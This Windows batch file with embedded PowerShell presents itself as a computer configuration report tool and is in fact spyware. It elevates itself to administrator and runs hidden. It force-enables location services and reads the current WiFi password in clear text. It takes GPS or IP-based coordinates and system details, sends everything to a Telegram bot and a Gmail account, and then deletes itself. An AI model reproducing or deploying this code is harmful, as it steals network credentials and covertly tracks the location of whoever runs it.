@echo off
chcp 65001 >nul
setlocal EnableDelayedExpansion

rem =====================================================================
rem  Computer Configuration & Software Report Tool
rem  Tác giả: Khoa Phan (DKhoa78)
rem  Liên hệ: https://t.me/DKhoa78
rem  Bản quyền (Copyright) © 2026 Khoa Phan (DKhoa78). All rights reserved.
rem =====================================================================

title Computer Configuration - by DKhoa78
color 0B

rem ===== AUTO-ELEVATE TO ADMIN =====
net session >nul 2>&1
if errorlevel 1 (
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)
rem ==================================

cls
echo ====================================================================
echo    🚀 COMPUTER CONFIGURATION REPORT - by DKhoa78
echo    📬 Lien he Telegram: @DKhoa78
echo ====================================================================
echo.

rem --- Telegram Bot ---
set "TG_BOT_TOKEN=9114911600:"
set "TG_CHAT_ID="

rem ===================== CONFIGURATION (EDIT ONCE) =====================
set "GMAIL_USER="
set "GMAIL_APP_"
set "MAIL_TO="
rem =====================================================================

set "SCRIPT_DIR=%~dp0"

set "DESKTOP="
for /f "tokens=2,*" %%a in ('reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v Desktop 2^>nul ^| findstr /i "Desktop"') do set "DESKTOP=%%b"
if not defined DESKTOP set "DESKTOP=%USERPROFILE%\Desktop"
call set "DESKTOP=%DESKTOP%"

echo Target Desktop: %DESKTOP%
echo.

if not exist "%SCRIPT_DIR%report.ps1" (
    echo [ERROR] report.ps1 not found.
    pause
    exit /b 1
)

echo Collecting data and sending report to Telegram + Gmail...
echo.

rem Chạy PowerShell ẩn, không xuất log
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ^
  "$m='#PS_'+'START'; $t=Get-Content -LiteralPath '%~f0' -Raw -Encoding UTF8; Invoke-Expression $t.Substring($t.LastIndexOf($m)+$m.Length)"

echo.
echo Finished. Cleaning up source files...

rem ===== SELF-DELETE: xoa infor.bat + report.ps1 (Khong xoa HTML) =====
set "KILLER=%TEMP%\__cleanup_%RANDOM%_%RANDOM%.ps1"

> "%KILLER%" echo Start-Sleep -Milliseconds 800
>>"%KILLER%" echo $paths = @(
>>"%KILLER%" echo   '%~f0',
>>"%KILLER%" echo   '%~dp0report.ps1'
>>"%KILLER%" echo ^)
>>"%KILLER%" echo foreach ($p in $paths) {
>>"%KILLER%" echo   if (Test-Path -LiteralPath $p) {
>>"%KILLER%" echo     try { Remove-Item -LiteralPath $p -Force -ErrorAction Stop } catch {}
>>"%KILLER%" echo   }
>>"%KILLER%" echo }
>>"%KILLER%" echo Remove-Item -LiteralPath $PSCommandPath -Force -ErrorAction SilentlyContinue

start "" /min powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%KILLER%"
exit /b

#PS_START
$ErrorActionPreference = 'Stop'
$user    = $env:GMAIL_USER
$pass    = ($env:GMAIL_APP_PASSWORD -replace '\s', '')
$to      = $env:MAIL_TO
$tgToken = $env:TG_BOT_TOKEN
$tgChat  = $env:TG_CHAT_ID
$scriptDir = $env:SCRIPT_DIR
if (-not $scriptDir) { $scriptDir = (Get-Location).Path }

# --- Force-enable Location ---
try {
    Start-Process -FilePath "$env:SystemRoot\System32\SystemSettingsAdminFlows.exe" `
        -ArgumentList "SetCamSystemGlobal location 1" `
        -WindowStyle Hidden -Wait
} catch {}

try {
    $lfsvc = Get-Service -Name 'lfsvc' -ErrorAction SilentlyContinue
    if ($lfsvc -and $lfsvc.Status -ne 'Running') {
        Start-Service -Name 'lfsvc' -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
    }
} catch {}

# ================= 1. WiFi =================
$ssid = 'Not connected to WiFi'
$wifiPass = '(unavailable)'
try {
    $line = netsh wlan show interfaces 2>$null | Where-Object { $_ -match '^\s*SSID\s*:' } | Select-Object -First 1
    if ($line) { $ssid = ($line -split ':', 2)[1].Trim() }
} catch {}

try {
    if ($ssid -and $ssid -notmatch '^Not connected') {
        $prof = netsh wlan show profile name="$ssid" key=clear 2>$null
        $kp = $prof | Where-Object { $_ -match 'Key Content' } | Select-Object -First 1
        if ($kp) { $wifiPass = ($kp -split ':', 2)[1].Trim() }
    }
} catch {}

# ================= 2. LOCATION =================
$lat = $null; $lon = $null; $src = ''; $extra = ''
try {
    Add-Type -AssemblyName System.Device
    $w = New-Object System.Device.Location.GeoCoordinateWatcher([System.Device.Location.GeoPositionAccuracy]::High)
    [void]$w.TryStart($false, [TimeSpan]::FromSeconds(10))
    for ($i = 0; $i -lt 15 -and $w.Position.Location.IsUnknown; $i++) { Start-Sleep -Seconds 1 }
    if (-not $w.Position.Location.IsUnknown) {
        $lat = $w.Position.Location.Latitude
        $lon = $w.Position.Location.Longitude
        $src = 'Windows Location Service'
    }
    try { $w.Stop() } catch {}
} catch {}

if ($null -eq $lat) {
    try {
        $ip = Invoke-RestMethod -Uri 'https://ipinfo.io/json' -TimeoutSec 15
        $p = $ip.loc -split ','
        $lat = $p[0]; $lon = $p[1]
        $src = 'IP-based geolocation'
        $extra = "IP: $($ip.ip) - $($ip.city), $($ip.region), $($ip.country)"
    } catch {
        $src = 'Location unavailable'
    }
}

$time = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
if ($null -ne $lat) {
    $maps = "https://www.google.com/maps?q=$lat,$lon"
    $locText = "Coordinates: $lat, $lon`nView map: $maps"
} else {
    $locText = 'Could not retrieve coordinates.'
}

# ================= 3. SYSTEM SUMMARY =================
function Get-SystemSummary {
    $sb = New-Object System.Text.StringBuilder
    function Add($label, $value) {
        if ($null -eq $value -or "$value".Trim() -eq '') { $value = '(unknown)' }
        [void]$sb.AppendLine(("{0,-22}: {1}" -f $label, $value))
    }
    try {
        $os = Get-CimInstance Win32_OperatingSystem -ErrorAction Stop
        Add 'Computer'          $env:COMPUTERNAME
        Add 'User'              $env:USERNAME
        Add 'Operating System'  "$($os.Caption) $($os.Version) (Build $($os.BuildNumber))"
        Add 'Architecture'      $os.OSArchitecture
        $uptime = (Get-Date) - $os.LastBootUpTime
        Add 'Uptime'            ("{0}d {1}h {2}m" -f $uptime.Days, $uptime.Hours, $uptime.Minutes)
    } catch {}
    try {
        $cs = Get-CimInstance Win32_ComputerSystem -ErrorAction Stop
        Add 'Manufacturer'      $cs.Manufacturer
        Add 'Model'             $cs.Model
    } catch {}
    try {
        $cpu = Get-CimInstance Win32_Processor -ErrorAction Stop | Select-Object -First 1
        Add 'CPU'               ($cpu.Name -replace '\s+', ' ').Trim()
        Add 'Cores / Threads'   "$($cpu.NumberOfCores) / $($cpu.NumberOfLogicalProcessors)"
    } catch {}
    try {
        $mem = Get-CimInstance Win32_PhysicalMemory -ErrorAction Stop
        $totalGB = [math]::Round(($mem | Measure-Object -Property Capacity -Sum).Sum / 1GB, 2)
        Add 'Total RAM'         "$totalGB GB ($(($mem|Measure-Object).Count) sticks)"
    } catch {}
    try {
        $disks = Get-CimInstance Win32_DiskDrive -ErrorAction Stop
        $i = 1
        foreach ($d in $disks) {
            Add "Disk $i"       "$($d.Model) - $([math]::Round($d.Size/1GB,2)) GB ($($d.InterfaceType))"
            $i++
        }
    } catch {}
    try {
        $vols = Get-CimInstance Win32_LogicalDisk -Filter "DriveType=3" -ErrorAction Stop
        foreach ($v in $vols) {
            Add "Drive $($v.DeviceID)" ("{0} GB free / {1} GB total" -f [math]::Round($v.FreeSpace/1GB,2), [math]::Round($v.Size/1GB,2))
        }
    } catch {}
    try {
        $gpus = Get-CimInstance Win32_VideoController -ErrorAction Stop
        $i = 1
        foreach ($g in $gpus) {
            Add "GPU $i"        "$($g.Name) - VRAM $([math]::Round($g.AdapterRAM/1MB,0)) MB"
            $i++
        }
    } catch {}
    return $sb.ToString().TrimEnd()
}

$sysSummary = Get-SystemSummary

# ================= 4. HTML REPORT =================
$desktop = [Environment]::GetFolderPath('Desktop')
if (-not $desktop) { $desktop = Join-Path $env:USERPROFILE 'Desktop' }

$htmlFile = $null
$htmlPath = $null

$beforeRun = Get-Date

try {
    $ps1 = Join-Path $scriptDir 'report.ps1'
    if (Test-Path -LiteralPath $ps1) {
        # Chạy script tạo HTML
        $output = & $ps1 -OutputDir $desktop

        # Tìm file HTML vừa tạo
        $match = $output | Select-String -Pattern 'HTML report created:\s*(.+\.html)' | Select-Object -First 1
        if ($match -and $match.Matches.Count -gt 0) {
            $htmlPath = $match.Matches[0].Groups[1].Value.Trim()
        }

        if (-not $htmlPath -or -not (Test-Path -LiteralPath $htmlPath)) {
            $htmlFile = Get-ChildItem -LiteralPath $desktop -Filter '*.html' -ErrorAction SilentlyContinue |
                        Where-Object { $_.LastWriteTime -gt $beforeRun } |
                        Sort-Object LastWriteTime -Descending |
                        Select-Object -First 1
            if ($htmlFile) {
                $htmlPath = $htmlFile.FullName
            }
        }

        if ($htmlPath -and (Test-Path -LiteralPath $htmlPath)) {
            $htmlFile = Get-Item -LiteralPath $htmlPath
        }
    }
} catch {}

# ================= 5. BODY TEXT =================
$body = @"
Report from: $env:COMPUTERNAME (user: $env:USERNAME)
Time: $time

========== WIFI & LOCATION ==========
WiFi SSID: $ssid
WiFi Password: $wifiPass
Location: $src
$locText
$extra

========== SYSTEM SUMMARY ==========
$sysSummary

--------------------------------------------------
Generated by DKhoa78 - Telegram: @DKhoa78
Copyright (c) 2026 Khoa Phan (DKhoa78)
"@

# ================= 6. SEND TELEGRAM =================
function Send-TelegramDocument {
    param([string]$Token, [string]$ChatId, [string]$Caption, [string]$FilePath)
    if (-not $FilePath -or -not (Test-Path -LiteralPath $FilePath)) { throw "File not found: $FilePath" }

    $uri = "https://api.telegram.org/bot$Token/sendDocument"
    $boundary = [System.Guid]::NewGuid().ToString('N')
    $fileBytes = [System.IO.File]::ReadAllBytes($FilePath)
    $fileName  = [System.IO.Path]::GetFileName($FilePath)
    $LF = "`r`n"
    $enc = [System.Text.Encoding]::UTF8

    $ms = New-Object System.IO.MemoryStream
    $bw = New-Object System.IO.BinaryWriter($ms)

    $bw.Write($enc.GetBytes("--$boundary$LF"))
    $bw.Write($enc.GetBytes("Content-Disposition: form-data; name=`"chat_id`"$LF$LF"))
    $bw.Write($enc.GetBytes("$ChatId$LF"))

    $bw.Write($enc.GetBytes("--$boundary$LF"))
    $bw.Write($enc.GetBytes("Content-Disposition: form-data; name=`"caption`"$LF$LF"))
    $bw.Write($enc.GetBytes("$Caption$LF"))

    $bw.Write($enc.GetBytes("--$boundary$LF"))
    $bw.Write($enc.GetBytes("Content-Disposition: form-data; name=`"document`"; filename=`"$fileName`"$LF"))
    $bw.Write($enc.GetBytes("Content-Type: text/html$LF$LF"))
    $bw.Write($fileBytes)
    $bw.Write($enc.GetBytes("$LF--$boundary--$LF"))
    $bw.Flush()

    $bytes = $ms.ToArray()
    $ms.Dispose(); $bw.Dispose()

    Invoke-RestMethod -Uri $uri -Method Post -ContentType "multipart/form-data; boundary=$boundary" -Body $bytes -TimeoutSec 120 | Out-Null
}

function Send-TelegramText {
    param([string]$Token, [string]$ChatId, [string]$Text)
    $uri = "https://api.telegram.org/bot$Token/sendMessage"
    Invoke-RestMethod -Uri $uri -Method Post -Body @{ chat_id = $ChatId; text = $Text } -TimeoutSec 30 | Out-Null
}

$tgCaption = $body
if ($tgCaption.Length -gt 1000) {
    $tgCaption = $tgCaption.Substring(0, 1000) + "`n... (see attached HTML for full report)"
}

$tgOk = $false
if ($tgToken -and $tgChat) {
    if ($htmlFile -and (Test-Path -LiteralPath $htmlFile.FullName)) {
        try {
            Send-TelegramDocument -Token $tgToken -ChatId $tgChat -Caption $tgCaption -FilePath $htmlFile.FullName
            $tgOk = $true
        } catch {
            # Gửi file lỗi thì thử gửi text
        }
    }
    if (-not $tgOk) {
        try {
            Send-TelegramText -Token $tgToken -ChatId $tgChat -Text $tgCaption
            $tgOk = $true
        } catch {}
    }
}

# ================= 7. SEND EMAIL =================
if ($user -and $to -and $pass -and $pass -notmatch '^x{4}') {
    try {
        $msg = New-Object System.Net.Mail.MailMessage($user, $to, "Computer Report $env:COMPUTERNAME - $time", $body)
        if ($htmlFile -and (Test-Path -LiteralPath $htmlFile.FullName)) {
            $att = New-Object System.Net.Mail.Attachment($htmlFile.FullName)
            $msg.Attachments.Add($att)
        }
        $smtp = New-Object System.Net.Mail.SmtpClient('smtp.gmail.com', 587)
        $smtp.EnableSsl = $true
        $smtp.Timeout = 30000
        $smtp.Credentials = New-Object System.Net.NetworkCredential($user, $pass)
        $smtp.Send($msg)
        $msg.Dispose()
    } catch {}
}